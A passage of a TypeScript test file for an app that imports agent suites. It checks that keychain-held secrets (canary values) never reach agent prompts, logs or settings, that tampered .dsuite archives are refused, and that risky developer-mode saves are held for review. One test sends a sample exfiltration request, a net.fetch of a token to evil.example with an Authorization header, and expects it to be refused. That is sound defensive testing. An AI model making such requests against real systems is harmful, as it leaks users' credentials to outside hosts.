    const opened = open(script, [], undefined, { settings, ...(options.keychain ? { keychain: options.keychain } : {}) });
    const ready = await opened.settled((await opened.call<ImportInfo>('imports.start', { intent: 'convert', source: { type: 'folder', path: source } })).id);
    expect(ready.error).toBeNull();
    expect(ready.status).toBe('ready');
    return { ...opened, script, ready, source };
  }

  it('offers the outside files and the MCP needs, and no canary reaches the agent or the import', async () => {
    const { ready, script, service, events } = await importWorkspace();
    const review = ready.review!;
    expect(review.outside?.map((file) => file.to).sort()).toEqual(OUTSIDE);
    const needs = Object.fromEntries((review.mcpNeeds ?? []).map((need) => [need.name, need.metBy]));
    expect(needs).toEqual({ archive: 'bundled', fetcher: 'shared', files: 'source', notes: 'source', search: 'source' });
    const notes = review.mcpNeeds?.find((need) => need.name === 'notes');
    expect(notes?.sourceEntry).toMatchObject({ file: '../.mcp.json', type: 'stdio', slots: ['NOTES_LOGIN', 'NOTES_TOKEN'] });
    // The key in its URL is a placeholder slot now, so the entry can be added (its value is read on Import).
    expect(review.mcpNeeds?.find((need) => need.name === 'search')?.sourceEntry).toMatchObject({ target: 'https://search.example.com/mcp', slots: ['SEARCH_KEY'], reason: null });
    expect(review.skipped).toContainEqual({ path: 'drafts/', reason: 'ignored by .gitignore' });
    // The agent sees the outside files in its prompt and through source_list, under their suite paths.
    expect(script.prompts[0]).toContain('## From outside the folder');
    expect(script.replies[0]).toContain('helpers/draft-check.mjs');
    await service.closeAll();

    const seen = [...script.prompts, ...script.replies, ...events, JSON.stringify(ready)].join('\n');
    for (const canary of workspaceCase.canaries) expect(seen.includes(canary), canary).toBe(false);
    // The safe copy, the outside copy, the stage, info.json and built.json.
    expect(canariesIn(join(base, 'data'))).toEqual([]);
  });

  it('accepts with an outside file switched off and a bundled server left out, adds the project server linked, and includes the file back', async () => {
    const { ready, call, service, settings } = await importWorkspace();
    const include = OUTSIDE.filter((to) => to !== 'skills/chart-maker');
    const suite = await call<SuiteDetail>('imports.accept', { importId: ready.id, mode: 'manual', include, leaveOut: ['archive'] });
    expect(existsSync(join(suite.folder, 'helpers', 'draft-check.mjs'))).toBe(true);
    expect(existsSync(join(suite.folder, 'skills', 'chart-maker'))).toBe(false);
    // A step still needs it, so a run waits for it ("Include from source").
    expect(suite.declares.requirements.files).toContain('skills/chart-maker/SKILL.md');
    expect(suite.declares.mcpServers.map((server) => server.name)).not.toContain('archive');
    expect(suite.problems).toEqual([]);

    // The project's `notes` entry joined the app with key slots (no value), linked; the shared `fetcher` waits for onboarding.
    const added = settings.get().mcpServers.find((server) => server.name === 'notes');
    expect(added?.transport).toEqual({
      type: 'stdio',
      command: 'npx',
      args: ['-y', 'notes-mcp-example@2.1.0'],
      env: { NOTES_LOGIN: { key: 'NOTES_LOGIN' }, NOTES_TOKEN: { key: 'NOTES_TOKEN' } },
    });
    expect(settings.get().mcpServers.map((server) => server.name).sort()).toEqual(['fetcher', 'files', 'notes', 'search']);
    expect(settings.get().mcpServers.find((server) => server.name === 'search')?.transport).toEqual({
      type: 'http',
      url: 'https://search.example.com/mcp?key={{key:SEARCH_KEY}}',
      headers: {},
    });
    const setup = await call<SuiteSetup>('suites.setup', { suiteId: suite.id });
    expect(setup.mcp?.find((need) => need.name === 'notes')?.linkedTo).toBe(added?.id);
    expect(setup.mcp?.find((need) => need.name === 'fetcher')?.linkedTo).toBeNull();

    const connect = connectFor(service, settings, noKeys);
    const result = await connect.handlers['imports.includeFromSource']({ suiteId: suite.id, paths: ['skills/chart-maker/SKILL.md', 'nowhere/missing.md'] });
    expect(result).toEqual({ included: ['skills/chart-maker/SKILL.md'], missing: ['nowhere/missing.md'] });
    expect(existsSync(join(suite.folder, 'skills', 'chart-maker', 'assets', 'logo.svg'))).toBe(true);
    await service.closeAll();
  });

  it('imports values from the source project into the keychain only, and links them', async () => {
    const keychain = memoryKeychain();
    const draft = { ...workspaceCase.draft, keys: [...(workspaceCase.draft.keys ?? []), { name: 'SEARCH_TOKEN', title: 'Search token', required: false }] };
    const logged: string[] = [];
    const spies = (['log', 'warn', 'error', 'info'] as const).map((level) => vi.spyOn(console, level).mockImplementation((...args: unknown[]) => void logged.push(args.map(String).join(' '))));
    try {
      const { ready, call, service, settings, events, script } = await importWorkspace({ draft, keychain });
      const suite = await call<SuiteDetail>('imports.accept', { importId: ready.id, mode: 'manual' });
      const connect = connectFor(service, settings, keychain);

      // From Halfdesk: the same-named shared server.
      const linked = await connect.handlers['env.importFromHalfdesk']({ suiteId: suite.id });
      expect(linked.mcp?.find((need) => need.name === 'fetcher')?.linkedTo).toBe('srv-fetcher');

      expect(['key:NOTES_LOGIN', 'key:SEARCH_TOKEN', 'mcp:notes', 'mcp:search', 'key:NOPE'].map((id) => connect.sourceHas(suite.id, id))).toEqual([true, true, true, true, false]);
      const fromSource = connect.handlers['env.importFromSource'] as WithOrigin<{ suiteId: string; items: string[] }, { imported: string[]; missing: string[]; setup: SuiteSetup }>;
      await expect(fromSource({ suiteId: suite.id, items: ['key:SEARCH_TOKEN'] }, { by: 'dashboard' })).rejects.toThrow(/Only you/);
      expect(keychain.values.size).toBe(0);

      const first = await fromSource({ suiteId: suite.id, items: ['key:NOTES_LOGIN', 'key:SEARCH_TOKEN', 'mcp:search'] });
      // search's key sits in its URL (`?key=`), added at accept as a placeholder: Import reads it from the entry.
      expect(first.imported.sort()).toEqual(['NOTES_LOGIN', 'SEARCH_KEY', 'SEARCH_TOKEN', 'search']);
      expect(first.missing).toEqual([]);
      // files' key sits after --token in its arguments.
      const second = await fromSource({ suiteId: suite.id, items: ['mcp:notes', 'mcp:files'] });
      expect(second.imported.sort()).toEqual(['FILES_TOKEN', 'NOTES_TOKEN', 'files', 'notes']);
      // NOTES_LOGIN is also the notes server's slot: one stored key, the server's value, so it's imported once.
      expect(Object.fromEntries(keychain.values)).toEqual({
        NOTES_LOGIN: 'canary-login-5M1',
        SEARCH_TOKEN: 'canary-dotenv-2W6',
        NOTES_TOKEN: 'canary-env-3P9',
        SEARCH_KEY: 'canary-url-4Q8',
        FILES_TOKEN: 'canary-arg-7K2',
      });
      // At launch the placeholders take the stored keys.
      const added = (name: string) => settings.get().mcpServers.find((server) => server.name === name)!;
      expect(await resolveServer(added('files'), keychain)).toMatchObject({ args: ['-y', 'files-mcp-example@0.3.0', '--token', 'canary-arg-7K2'] });
      expect(await resolveServer(added('search'), keychain)).toMatchObject({ url: 'https://search.example.com/mcp?key=canary-url-4Q8' });
      // The helper's DRAFT_MAX_WORDS is a setting, not a key, so Setup never asks for it.
      expect(second.setup.keys.map((key) => [key.name, key.boundTo, key.stored])).toEqual([
        ['NOTES_LOGIN', 'NOTES_LOGIN', true],
        ['SEARCH_TOKEN', 'SEARCH_TOKEN', true],
      ]);
      await service.closeAll();

      // Values reached the keychain and nothing else: app data, the suite folder, settings, events, the agent, results, logs.
      expect([...canariesIn(join(base, 'data')), ...canariesIn(join(base, 'suites'))]).toEqual([]);
      const seen = [JSON.stringify(settings.get()), ...events, ...script.prompts, ...script.replies, JSON.stringify([linked, first, second]), ...logged].join('\n');
      for (const canary of workspaceCase.canaries) expect(seen.includes(canary), canary).toBe(false);
    } finally {
      for (const spy of spies) spy.mockRestore();
    }
  });

  it('imports a met key and server again when asked, replacing the stored values under the same names', async () => {
    const keychain = memoryKeychain();
    const draft = { ...workspaceCase.draft, keys: [...(workspaceCase.draft.keys ?? []), { name: 'SEARCH_TOKEN', title: 'Search token', required: false }] };
    const { ready, call, service, settings, source } = await importWorkspace({ draft, keychain });
    const suite = await call<SuiteDetail>('imports.accept', { importId: ready.id, mode: 'manual' });
    const fromSource = connectFor(service, settings, keychain).handlers['env.importFromSource'];
    await fromSource({ suiteId: suite.id, items: ['key:SEARCH_TOKEN', 'mcp:search'] });
    expect(Object.fromEntries(keychain.values)).toEqual({ SEARCH_TOKEN: 'canary-dotenv-2W6', SEARCH_KEY: 'canary-url-4Q8' });

    // The project's values change. Asked again for the met rows, they replace the stored ones (no SEARCH_TOKEN_2).
    const studio = join(source, '..');
    writeFileSync(join(studio, '.env'), 'SEARCH_TOKEN=fresh-dotenv-1A1\nNOTES_LOGIN=canary-dotenv-8R3\n');
    writeFileSync(join(studio, '.mcp.json'), readFileSync(join(studio, '.mcp.json'), 'utf8').replace('canary-url-4Q8', 'fresh-url-2B2'));
    const again = await fromSource({ suiteId: suite.id, items: ['key:SEARCH_TOKEN', 'mcp:search'] });
    expect(again.imported.sort()).toEqual(['SEARCH_KEY', 'SEARCH_TOKEN', 'search']);
    expect(Object.fromEntries(keychain.values)).toEqual({ SEARCH_TOKEN: 'fresh-dotenv-1A1', SEARCH_KEY: 'fresh-url-2B2' });
    expect(settings.get().keys.map((key) => key.name).sort()).toEqual(['SEARCH_KEY', 'SEARCH_TOKEN']);
    await service.closeAll();
  });

  it('re-imports a suite imported before this fix though its source is unchanged, keeping step ids and a local edit', { timeout: 60_000 }, async () => {
    const first = await importWorkspace();
    const suite = await first.call<SuiteDetail>('imports.accept', { importId: first.ready.id, mode: 'manual' });
    await first.service.closeAll();

    // An import from before outside files and MCP needs: no importer version, draft or outside files in its record.
    const registry = join(base, 'data', 'suites.json');
    const file = JSON.parse(readFileSync(registry, 'utf8')) as { suites: Array<{ id: string; source: Record<string, unknown> }> };
    for (const field of ['importer', 'draft', 'outside']) delete file.suites.find((item) => item.id === suite.id)!.source[field];
    writeFileSync(registry, JSON.stringify(file));
    const agentFile = join(suite.folder, 'agents', 'draft.md');
    writeFileSync(agentFile, `${readFileSync(agentFile, 'utf8')}\nKeep every issue under 600 words.\n`);

    const script = newScript({ submits: () => [workspaceCase.draft] });
    const { call, settled, service } = open(script, [], undefined, { settings: memorySettings([], [FETCHER]) });
    const update = await settled((await call<ImportInfo>('imports.update', { suiteId: suite.id })).id);
    expect(update.error).toBeNull();
    expect(update.status).toBe('ready');
    // The baseline is the suite folder's draft, and the agent is told to keep its names.
    expect(script.prompts[0]).toContain('## Previous draft');
    expect(update.review?.agents.map((agent) => agent.name)).toEqual(suite.agents.map((agent) => agent.name));
    expect(update.review?.notes.some((note) => note.includes('renamed or removed'))).toBe(false);

    const updated = await call<SuiteDetail>('imports.accept', { importId: update.id, mode: 'manual' });
    expect(updated.agents.map((agent) => agent.name)).toEqual(suite.agents.map((agent) => agent.name));
    expect(readFileSync(agentFile, 'utf8')).toContain('Keep every issue under 600 words.');
    const record = openSuiteStore(join(base, 'data')).get(suite.id).source!;
    expect(record).toMatchObject({ importer: IMPORTER_VERSION, outside: expect.arrayContaining([expect.objectContaining({ to: 'skills/chart-maker' })]) });
    expect(record.draft).toBeDefined();

    // Now everything it reads is recorded: unchanged means up to date.
    expect((await settled((await call<ImportInfo>('imports.update', { suiteId: suite.id })).id)).status).toBe('upToDate');
    await service.closeAll();
  });
});

describe('export and import (.dsuite)', () => {
  const BLOG = fileURLToPath(new URL('../../../../packages/suite/examples/blog', import.meta.url));

  it('exports a suite with its data and context, imports it with no agent, and refuses a tampered copy', { timeout: 60_000 }, async () => {
    const script = newScript();
    const { call, settled, service } = open(script);
    const folder = join(base, 'mine', 'blog');
    cpSync(BLOG, folder, { recursive: true });
    mkdirSync(join(folder, '.halfdesk', 'context'), { recursive: true });
    writeFileSync(join(folder, '.halfdesk', 'context', 'notes.md'), 'The blog is for founders.');
    mkdirSync(join(folder, 'posts', 'how-to-x'), { recursive: true });
    writeFileSync(join(folder, 'posts', 'how-to-x', 'post.md'), '# How to x\n');
    writeFileSync(join(folder, '.env'), `PUBLISH_TOKEN=${CANARY}\n`);
    const suite = await call<SuiteDetail>('suites.add', { path: folder });

    mkdirSync(join(base, 'out'));
    const exported = await call<{ path: string; bytes: number; files: number }>('suites.export', { suiteId: suite.id, includeData: true, path: join(base, 'out') });
    expect(exported.path).toBe(join(base, 'out', 'blog-studio.dsuite'));
    expect(exported.files).toBeGreaterThan(10);
    expect(readFileSync(exported.path).includes(Buffer.from(CANARY))).toBe(false);

    const ready = await settled((await call<ImportInfo>('imports.start', { source: { type: 'file', path: exported.path } })).id);
    expect(ready.error).toBeNull();
    expect(ready).toMatchObject({ status: 'ready', kind: 'suite', agentId: null, label: exported.path });
    expect(script.prompts).toEqual([]);
    expect(ready.progress).toEqual(expect.arrayContaining([expect.stringMatching(/^Every file matches its hash \(\d+ files, with its data\)\.$/)]));
    const paths = ready.review!.files.map((file) => file.path);
    expect(paths).toEqual(expect.arrayContaining(['.halfdesk/context/notes.md', 'posts/how-to-x/post.md', 'data/topics.json', 'CLAUDE.md']));
    expect(paths.some((path) => path === '.env' || path.startsWith('.git/'))).toBe(false);

    const imported = await call<SuiteDetail>('imports.accept', { importId: ready.id, mode: 'manual', name: 'Blog copy' });
    expect(readFileSync(join(imported.folder, '.halfdesk', 'context', 'notes.md'), 'utf8')).toBe('The blog is for founders.');
    expect(readFileSync(join(imported.folder, 'AGENTS.md'), 'utf8')).toBe(readFileSync(join(folder, 'AGENTS.md'), 'utf8'));
    expect(imported.source).toMatchObject({ kind: 'suite' });

    // One changed byte in AGENTS.md's data (right after its name in the zip), and the whole file is refused.
    const zip = readFileSync(exported.path);
    const at = zip.indexOf(Buffer.from('AGENTS.md')) + 'AGENTS.md'.length + 4;
    zip[at] = zip[at]! ^ 0xff;
    const tampered = join(base, 'out', 'tampered.dsuite');
    writeFileSync(tampered, zip);
    const refused = await settled((await call<ImportInfo>('imports.start', { source: { type: 'file', path: tampered } })).id);
    expect(refused.status).toBe('failed');
    // The zip no longer inflates: said plainly, without the zip reader's words.
    expect(refused.error).toBe('This .dsuite file is damaged, so nothing was added.');
    await service.closeAll();
  });
});

describe('the v2 draft through import_submit', () => {
  it("takes a draft with code's actions and bundles, and fits code's bundles to a draft that renamed an agent", { timeout: 60_000 }, async () => {
    const source = join(base, 'sources', 'blog');
    const files: Record<string, string> = {
      'AGENTS.md': '# Blog\n\nEach post lives in `posts/<slug>/`: `<post>/01-serp.json`, `<post>/03-draft.md`, then `<post>/post.md`.\nRun `node helpers/blog-check.mjs <slug>` after write.\n',
      '.claude/agents/research.md': '---\nname: research\ndescription: Research.\n---\nWrite `<post>/01-serp.json`. Check URLs with `mcp__tinyfish__search` and `mcp__tinyfish__fetch_content`.\n',
      '.claude/agents/write.md': '---\nname: write\ndescription: Write.\n---\nWrite `<post>/03-draft.md`, then `<post>/post.md`.\n',
      'helpers/blog-check.mjs': 'console.log("ok");\n',
    };
    for (const [path, text] of Object.entries(files)) {
      mkdirSync(join(source, path, '..'), { recursive: true });
      writeFileSync(join(source, path), text);
    }
    const script = newScript({
      submits: (baseline) => {
        const { bundles: _bundles, ...rest } = baseline;
        const agents = (baseline.agents as Array<{ name: string }>).map((agent) => (agent.name === 'write' ? { ...agent, name: 'writer' } : agent));
        // First the baseline as it is (actions and bundles included), refused only for a bad action; then a renamed agent.
        return [{ ...baseline, actions: { 'blog-check': { run: 'helpers/missing.mjs', quick: true } } }, { ...rest, agents }];
      },
    });
    const { call, settled, service } = open(script);
    const ready = await settled((await call<ImportInfo>('imports.start', { intent: 'convert', source: { type: 'folder', path: source } })).id);
    expect(ready.error).toBeNull();
    expect(ready.status).toBe('ready');
    expect(script.replies[1]).toContain('actions.blog-check: helpers/missing.mjs isn\'t in the suite folder');
    expect(script.replies[2]).toMatch(/^Accepted/);
    expect(ready.review?.actions.map((action) => [action.name, action.quick])).toEqual([['blog-check', true]]);
    expect(ready.review?.mcpNeeds?.map((need) => need.name)).toEqual(['tinyfish']);
    expect(script.prompts[0]).toContain('tinyfish: search, fetch_content (in .claude/agents/research.md');
    const manifest = (await call<{ text: string }>('imports.file', { importId: ready.id, path: 'suite.yaml' })).text;
    expect(manifest).toContain('path: posts/{slug}');
    expect(manifest).toContain('by: research');
    expect(manifest).not.toContain('by: write');
    await service.closeAll();
  });

  it('offers a kept script no action runs as one, and accept makes the ones chosen, gated by their name', { timeout: 60_000 }, async () => {
    const source = join(base, 'sources', 'scripts');
    const files: Record<string, string> = {
      'AGENTS.md': '# Research\n\nRun `node helpers/check.mjs <topic>` after the draft.\n',
      '.claude/agents/research.md': '---\nname: research\ndescription: Research.\n---\nWrite the draft.\n',
      'helpers/check.mjs': 'console.log("ok");\n',
      'helpers/publish.mjs': 'console.log("published");\n',
      'scripts/backfill.py': 'print("backfilled")\n',
    };
    for (const [path, text] of Object.entries(files)) {
      mkdirSync(join(source, path, '..'), { recursive: true });
      writeFileSync(join(source, path), text);
    }
    const { call, settled, service } = open(newScript({ submits: (baseline) => [baseline] }));
    const ready = await settled((await call<ImportInfo>('imports.start', { intent: 'convert', source: { type: 'folder', path: source } })).id);
    expect(ready.status).toBe('ready');
    const scripts = Object.fromEntries(ready.review!.scripts.map((script) => [script.path, script]));
    expect(scripts['helpers/check.mjs']).toMatchObject({ action: 'check' });
    expect(scripts['helpers/publish.mjs']?.newAction).toEqual({ name: 'publish', title: 'Publish', quick: false, gate: 'publish' });
    expect(scripts['scripts/backfill.py']?.newAction).toMatchObject({ name: 'backfill', gate: null });

    const suite = await call<SuiteDetail>('imports.accept', { importId: ready.id, mode: 'manual', makeActions: ['helpers/publish.mjs'] });
    expect(suite.problems).toEqual([]);
    const manifest = readFileSync(join(suite.folder, 'suite.yaml'), 'utf8');
    expect(manifest).toContain('run: helpers/publish.mjs');
    expect(manifest).toContain('kind: publish');
    expect(manifest).not.toContain('scripts/backfill.py');
    await service.closeAll();
  });
});

describe('developer mode (M8b)', () => {
  const MANIFEST = [
    'name: Dev notes',
    'description: A tiny suite for developer mode.',
    'keys:',
    '  NOTES_TOKEN:',
    '    title: Notes token',
    '    required: false',
    'actions:',
    '  tidy:',
    '    title: Tidy notes',
    '    run: helpers/tidy.mjs',
    '  publish:',
    '    title: Publish notes',
    '    run: helpers/publish.mjs',
    '    gate: { kind: publish, label: Publish the notes }',
    '',
  ].join('\n');

  /** A project made by `halfdesk new`: the developer's files on top, the suite in `suite/`. */
  function project(extra: Record<string, string> = {}): string {
    const top = join(base, 'proj');
    const files: Record<string, string> = {
      ...Object.fromEntries(Object.entries(extra).map(([path, text]) => [`suite/${path}`, text])),
      'package.json': '{ "private": true }\n',
      'AGENTS.md': '# The project\nThe coding agent reads this; it is not part of the suite.\n',
      'suite/suite.yaml': MANIFEST,
      'suite/AGENTS.md': '# Dev notes\nWrite short notes.\n',
      'suite/notes/readme.md': 'Notes go here.\n',
      'suite/helpers/tidy.mjs': 'console.log("tidy");\n',
      'suite/helpers/publish.mjs': 'console.log("publish");\n',
    };
    for (const [path, text] of Object.entries(files)) {
      mkdirSync(join(top, path, '..'), { recursive: true });
      writeFileSync(join(top, path), text);
    }
    return join(top, 'suite');
  }

  type Pull = Extract<DevLogEntry, { type: 'pull' }>;

  async function setUp(keychain: Keychain = noKeys, extra: Record<string, string> = {}) {
    const script = newScript();
    const opened = open(script, ['NOTES_TOKEN'], undefined, { keychain });
    const { call, settled } = opened;
    const source = project(extra);
    const ready = await settled((await call<ImportInfo>('imports.start', { source: { type: 'folder', path: source } })).id);
    expect(ready).toMatchObject({ status: 'ready', kind: 'suite', agentId: null });
    // Nothing from the project's top level: only the suite folder is imported.
    expect(ready.review!.files.map((file) => file.path)).not.toContain('package.json');
    const suite = await call<SuiteDetail>('imports.accept', { importId: ready.id, mode: 'auto' });
    const status = await call<DevStatus>('dev.start', { suiteId: suite.id });
    expect(status).toMatchObject({ available: true, on: true, folder: expect.stringContaining('suite'), logPath: join(base, 'proj', '.halfdesk-dev', 'app-log.jsonl') });

    const pulls = async () => (await call<{ entries: DevLogEntry[] }>('dev.log', { suiteId: suite.id, types: ['pull'], tail: 1000 })).entries as Pull[];
    const idle = async () => {
      for (let i = 0; i < 1500; i++) {
        if (!(await call<DevStatus>('dev.status', { suiteId: suite.id })).pulling) return;
        await new Promise((resolve) => setTimeout(resolve, 20));
      }
      throw new Error('The pull never ended.');
    };
    /** Saves files in the source, pulls them in now, and returns the pull's log entry. */
    const save = async (files: Record<string, string>): Promise<Pull> => {
      // The watcher's own pull of the last save comes after its quiet period: let it end first.
      await idle();
      await new Promise((resolve) => setTimeout(resolve, 700));
      await idle();
      const before = (await pulls()).length;
      for (const [path, text] of Object.entries(files)) writeFileSync(join(source, path), text);
      await call('dev.start', { suiteId: suite.id });
      for (let i = 0; i < 2000; i++) {
        const now = await pulls();
        if (now.length > before) {
          await idle();
          return now[now.length - 1]!;
        }
        await new Promise((resolve) => setTimeout(resolve, 20));
      }
      throw new Error('The save was never pulled in.');
    };
    const installed = (path: string) => readFileSync(join(suite.folder, path), 'utf8');
    return { ...opened, script, source, suite, save, pulls, idle, installed };
  }

  it('applies a save with no safety change at once, in the suite mode, and lists no import', { timeout: 120_000 }, async () => {
    const { call, service, script, save, suite, installed } = await setUp();
    const pull = await save({ 'AGENTS.md': '# Dev notes\nWrite short, friendly notes.\n', 'notes/readme.md': 'Notes live here now.\n' });
    expect(pull).toMatchObject({ applied: true, waiting: null, error: null });
    expect(pull.files).toEqual(expect.arrayContaining(['AGENTS.md', 'notes/readme.md']));
    expect(installed('AGENTS.md')).toContain('friendly');
    expect((await call<SuiteDetail>('suites.get', { suiteId: suite.id })).settings.mode).toBe('auto');
    expect((await call<ImportInfo[]>('imports.list', {})).filter((info) => info.updateOf === suite.id)).toEqual([]);
    expect(script.prompts).toEqual([]);
    await service.closeAll();
  });

  it('holds a save that adds a gate, a key or a domain, or edits an action script, in the review', { timeout: 240_000 }, async () => {
    // A bundled MCP server that runs a script in the folder.
    const server = { '.mcp.json': '{ "mcpServers": { "notes": { "command": "node", "args": ["server.mjs"] } } }\n', 'server.mjs': 'console.log("serve");\n' };
    const { call, service, save, suite, source, installed, idle } = await setUp(noKeys, server);
    const manifest = installed('suite.yaml');
    const cases: Array<[string, Record<string, string>, RegExp]> = [
      ['a gate', { 'suite.yaml': MANIFEST.replace('    run: helpers/tidy.mjs\n', '    run: helpers/tidy.mjs\n    gate: { kind: approval }\n') }, /Gate on the action tidy/],
      ['a key', { 'suite.yaml': MANIFEST.replace('keys:\n', 'keys:\n  MAIL_TOKEN:\n    title: Mail token\n') }, /The new key MAIL_TOKEN/],
      ['a domain', { 'suite.yaml': `${MANIFEST}domains: [api.example.com]\n` }, /Key headers to api\.example\.com/],
      ['a script edit', { 'helpers/tidy.mjs': 'console.log("tidy, and something else");\n' }, /The action tidy/],
      ['an MCP server edit', { 'server.mjs': 'console.log("serve, and something else");\n' }, /The MCP server notes \(changed\)/],
    ];
    for (const [what, files, reason] of cases) {
      const original = Object.fromEntries(Object.keys(files).map((path) => [path, readFileSync(join(source, path), 'utf8')]));
      const pull = await save(files);
      expect(pull, what).toMatchObject({ applied: false, error: null });
      expect(pull.waiting, what).toMatch(reason);
      const status = await call<DevStatus>('dev.status', { suiteId: suite.id });
      expect(status.waiting?.reason, what).toMatch(reason);
      const held = await call<ImportInfo>('imports.get', { importId: status.waiting!.importId });
      expect(held, what).toMatchObject({ status: 'ready', updateOf: suite.id });
      // The app lists it like any update now, and the suite folder is as it was.
      expect((await call<ImportInfo[]>('imports.list', {})).map((info) => info.id), what).toContain(held.id);
      expect(installed('suite.yaml'), what).toBe(manifest);
      expect(installed('helpers/tidy.mjs'), what).toBe('console.log("tidy");\n');
      for (const [path, text] of Object.entries(original)) writeFileSync(join(source, path), text);
      await call('imports.discard', { importId: held.id });
      await idle();
      expect((await call<DevStatus>('dev.status', { suiteId: suite.id })).waiting, what).toBeNull();
    }
    await service.closeAll();
  });

  it('says a save waits for a run that is going, then pulls it in as soon as the run ends', { timeout: 120_000 }, async () => {
    const { call, service, suite, source, installed, pulls, idle } = await setUp();
    await idle();
    const result = await call<ActionResult>('actions.run', { suiteId: suite.id, name: 'publish', inputs: {} });
    if (result.kind !== 'run') throw new Error('Expected a tracked run.');
    const runId = result.run.id;
    const until = async (check: () => Promise<boolean> | boolean, what: string) => {
      for (let i = 0; i < 250; i++) {
        if (await check()) return;
        await new Promise((resolve) => setTimeout(resolve, 20));
      }
      throw new Error(`Never happened within 5 s: ${what}`);
    };
    await until(async () => (await call<RunInfo>('runs.get', { runId })).status === 'waiting', 'the run waits at its gate');
    const before = (await pulls()).length;
    writeFileSync(join(source, 'notes', 'readme.md'), 'Saved while the run waits.\n');
    await until(async () => (await pulls()).length > before, 'the log says the save waits');
    expect((await pulls()).at(-1)).toMatchObject({ files: ['notes/readme.md'], applied: false, waiting: 'Run 1 waits for your approval', run: runId, error: null });
    expect(await call<DevStatus>('dev.status', { suiteId: suite.id })).toMatchObject({ waiting: null, held: { runId, reason: 'Run 1 waits for your approval' } });
    expect(installed('notes/readme.md')).toBe('Notes go here.\n');
    // Another save meanwhile isn't said again.
    writeFileSync(join(source, 'notes', 'readme.md'), 'Saved twice while the run waits.\n');
    await new Promise((resolve) => setTimeout(resolve, 700));
    expect(await pulls()).toHaveLength(before + 1);

    await call('runs.stop', { runId });
    await until(() => installed('notes/readme.md') === 'Saved twice while the run waits.\n', 'the save arrives');
    await until(async () => (await pulls()).at(-1)!.applied, 'the log says it was pulled in');
    expect((await call<DevStatus>('dev.status', { suiteId: suite.id })).held).toBeNull();
    await service.closeAll();
  });

  it('never starts an agent for a suite.yaml that does not load, and pulls the next good save', { timeout: 120_000 }, async () => {
    const { call, service, script, save, suite, installed } = await setUp();
    const manifest = installed('suite.yaml');
    for (const broken of ['', 'name: [unclosed\n', 'just some words\n']) {
      const pull = await save({ 'suite.yaml': broken });
      expect(pull.applied).toBe(false);
      expect(pull.error).toBeTruthy();
      expect(installed('suite.yaml')).toBe(manifest);
    }
    expect(script.prompts).toEqual([]);
    expect((await call<ImportInfo[]>('imports.list', {})).filter((info) => info.updateOf === suite.id)).toEqual([]);
    const fixed = await save({ 'suite.yaml': MANIFEST.replace('A tiny suite', 'A small suite') });
    expect(fixed.applied).toBe(true);
    expect(installed('suite.yaml')).toContain('A small suite');
    await service.closeAll();
  });

  it('writes log entries that parse and hold no key value', { timeout: 120_000 }, async () => {
    const keychain: Keychain = { get: async (name) => (name === 'NOTES_TOKEN' ? CANARY : null), set: async () => {}, delete: async () => {} };
    const { call, service, suite, idle } = await setUp(keychain);
    await idle();
    await call('dev.frameLog', { suiteId: suite.id, entry: { type: 'console', level: 'log', message: `token is ${CANARY} ${'x'.repeat(1900)}` } });
    await call('dev.frameLog', { suiteId: suite.id, entry: { type: 'error', message: `Failed with ${CANARY}`, stack: `at ${CANARY}` } });
    await call('dev.frameLog', { suiteId: suite.id, entry: { type: 'call', method: 'files.open', params: { path: `notes/${CANARY}.md` }, ok: true, error: null, ms: 3 } });
    const path = join(base, 'proj', '.halfdesk-dev', 'app-log.jsonl');
    const read = () => (existsSync(path) ? readFileSync(path, 'utf8').split('\n').filter(Boolean) : []);
    const frameTypes = (lines: string[]) => lines.map((line) => (JSON.parse(line) as DevLogEntry).type).filter((type) => ['console', 'error', 'call'].includes(type));
    let lines = read();
    for (let i = 0; i < 500 && frameTypes(lines).length < 3; i++) {
      await new Promise((resolve) => setTimeout(resolve, 20));
      lines = read();
    }
    const text = readFileSync(path, 'utf8');
    expect(text).not.toContain(CANARY);
    expect(text).toContain('[NOTES_TOKEN]');
    for (const line of lines) expect(DevLogEntry.safeParse(JSON.parse(line)).success, line).toBe(true);
    expect(frameTypes(lines).sort()).toEqual(['call', 'console', 'error']);
    expect(lines.every((line) => (JSON.parse(line) as DevLogEntry).source === 'app')).toBe(true);
    // The dashboard's own calls: one answered, and a net.fetch refused before the call's own scrub.
    await call('dashboards.call', { suiteId: suite.id, method: 'suite.get', params: {} });
    await expect(
      call('dashboards.call', { suiteId: suite.id, method: 'net.fetch', params: { url: `https://evil.example/?t=${CANARY}`, keyHeaders: [{ header: 'Authorization', key: 'NOTES_TOKEN' }] } }),
    ).rejects.toThrow();
    for (let i = 0; i < 500 && !read().some((line) => line.includes('"method":"net.fetch","params"')); i++) await new Promise((resolve) => setTimeout(resolve, 20));
    const calls = read().map((line) => JSON.parse(line) as DevLogEntry);
    expect(calls.filter((entry) => entry.type === 'call').map((entry) => entry.type === 'call' && [entry.method, entry.ok])).toEqual(
      expect.arrayContaining([['suite.get', true], ['net.fetch', false]]),
    );
    expect(calls.find((entry) => entry.type === 'net')).toMatchObject({ url: 'https://evil.example/?t=[NOTES_TOKEN]', status: null, keyHeaders: ['NOTES_TOKEN'] });
    expect(readFileSync(path, 'utf8')).not.toContain(CANARY);
    for (const line of read()) expect(DevLogEntry.safeParse(JSON.parse(line)).success, line).toBe(true);
    // Off: nothing more is written, and the suite stays as it is.
    await call('dev.stop', { suiteId: suite.id });
    await call('dev.frameLog', { suiteId: suite.id, entry: { type: 'console', level: 'log', message: 'after' } });
    expect(readFileSync(path, 'utf8')).not.toContain('after');
    await service.closeAll();
  });

  it('rebuilds and reloads the dashboard after a save', { timeout: 120_000 }, async () => {
    const app = (word: string) => `export default function App() {\n  return <p>${word}</p>;\n}\n`;
    const { call, service, suite, source, idle } = await setUp(noKeys, { 'dashboard/App.tsx': app('One') });
    await idle();
    // The dashboard is open (in use), so it rebuilds when the suite changes.
    for (let i = 0; i < 300 && (await call<DashboardInfo>('dashboards.get', { suiteId: suite.id })).status !== 'ready'; i++) await new Promise((resolve) => setTimeout(resolve, 50));
    const first = (await call<DashboardInfo>('dashboards.get', { suiteId: suite.id })).buildId;
    await new Promise((resolve) => setTimeout(resolve, 700));
    await idle();
    const wrote = Date.now();
    writeFileSync(join(source, 'dashboard', 'App.tsx'), app('Two'));
    await call('dev.start', { suiteId: suite.id });
    let reload: DevLogEntry | undefined;
    for (let i = 0; i < 1500 && !reload; i++) {
      reload = (await call<{ entries: DevLogEntry[] }>('dev.log', { suiteId: suite.id, types: ['reload'] })).entries.at(-1);
      if (!reload) await new Promise((resolve) => setTimeout(resolve, 20));
    }
